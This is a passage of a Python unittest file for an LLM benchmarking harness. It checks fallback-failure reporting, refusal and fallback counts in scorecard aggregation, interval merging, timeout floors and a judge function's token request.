            ov = mac_bench.overview(fb_mac)
            self.assertEqual(ov["state"], "fallback_failed")
            self.assertTrue(ov["fallback_failed"])
            self.assertEqual(ov["fallbacks"], 1)
            self.assertEqual(ov["fallback_models"], ["claude-opus-5-5"])
            self.assertNotIn("pass_pct", ov)

            # frontier_scorecard propagates fallback_failed + refusals and excludes fallback stages from composites
            sc = aggregate_artifacts(
                model="claude-opus-5-6",
                pack="Claude-Opus-5.6",
                gambit_docs={
                    "math_500": {
                        "schema": "openllms-gambit/1.0",
                        "suite": "math_500",
                        "model": "claude-opus-5-6",
                        "pack": "Claude-Opus-5.6",
                        "summary": g_doc["summary"],
                        "rows": gambit_rows,
                    },
                    "hle_diamond": {
                        "schema": "openllms-gambit/1.0",
                        "suite": "hle_diamond",
                        "model": "claude-opus-5-6",
                        "pack": "Claude-Opus-5.6",
                        "summary": {"state": "scored", "n": 200, "score_pct": 62.0, "refusals": 18, "errors": 0, "leaks": 0},
                    },
                },
            )
            self.assertEqual(sc["pillars"]["math_500"]["state"], "fallback_failed")
            self.assertIsNone(sc["pillars"]["math_500"]["score_pct"])
            self.assertTrue(sc["pillars"]["math_500"]["fallback_failed"])
            self.assertEqual(sc["pillars"]["hle_diamond"]["refusals"], 18)
            self.assertEqual(sc["summary"]["total_refusals"], 18)
            self.assertEqual(sc["summary"]["total_fallbacks"], 1)
            self.assertEqual(sc["summary"]["fallback_models"], ["claude-opus-5-5"])
            self.assertEqual(sc["summary"]["gambit_upstream_composite"], 62.0)
            self.assertEqual(sc["summary"]["gambit_upstream_count"], 1)
        finally:
            if added_path and bench_dir in sys.path:
                sys.path.remove(bench_dir)

    def test_active_wall_interval_merge_and_timeout_judge_floors(self) -> None:
        import sys
        from unittest import mock

        bench_dir = str(Path(__file__).resolve().parent.parent / "benchmarks")
        added_path = False
        if bench_dir not in sys.path:
            sys.path.insert(0, bench_dir)
            added_path = True
        try:
            import iq_standard
            import mac_bench
            from benchmarks.suites.runtime import judge_answer

            # Overlapping Stage-B intervals collapse; multi-hour idle gap excluded
            total = iq_standard._merge_intervals_seconds([
                (100.0, 200.0),
                (150.0, 260.0),   # overlaps first -> union [100, 260] = 160s
                (10000.0, 10040.0),  # after idle gap -> +40s
                (500.0, 500.0),   # zero-length ignored
                (600.0, 550.0),   # negative ignored
            ])
            self.assertAlmostEqual(total, 200.0, places=6)

            # mac_bench.options timeout floors: off c=8 stays 120s, off c>=16 is 300s, high is 1200s
            self.assertEqual(
                mac_bench.options(SimpleNamespace(effort="off", max_tokens=None, timeout=None, concurrency=8), "holdout").timeout,
                120,
            )
            self.assertEqual(
                mac_bench.options(SimpleNamespace(effort="off", max_tokens=None, timeout=None, concurrency=32), "ifbench-all").timeout,
                300,
            )
            self.assertGreaterEqual(
                mac_bench.options(SimpleNamespace(effort="high", max_tokens=None, timeout=None, concurrency=8), "ifbench-all").timeout,
                1200,
            )
            self.assertGreaterEqual(
                mac_bench.options(SimpleNamespace(effort="medium", max_tokens=None, timeout=None, concurrency=8), "ifbench-all").timeout,
                900,
            )

            # judge_answer requests >= 4096 max_tokens to avoid truncation on HLE-Diamond proofs
            fake_judge = mock.MagicMock()
            fake_judge.max_tokens = 2048
            fake_judge.chat.return_value = {"content": "YES", "finish_reason": "stop"}
            self.assertTrue(judge_answer("2+2?", "4", "4", fake_judge))
            sent_mt = fake_judge.chat.call_args.kwargs.get("max_tokens")
            self.assertIsNotNone(sent_mt)
            self.assertGreaterEqual(sent_mt, 4096)
        finally:
            if added_path and bench_dir in sys.path:
                sys.path.remove(bench_dir)


if __name__ == "__main__":
    unittest.main()
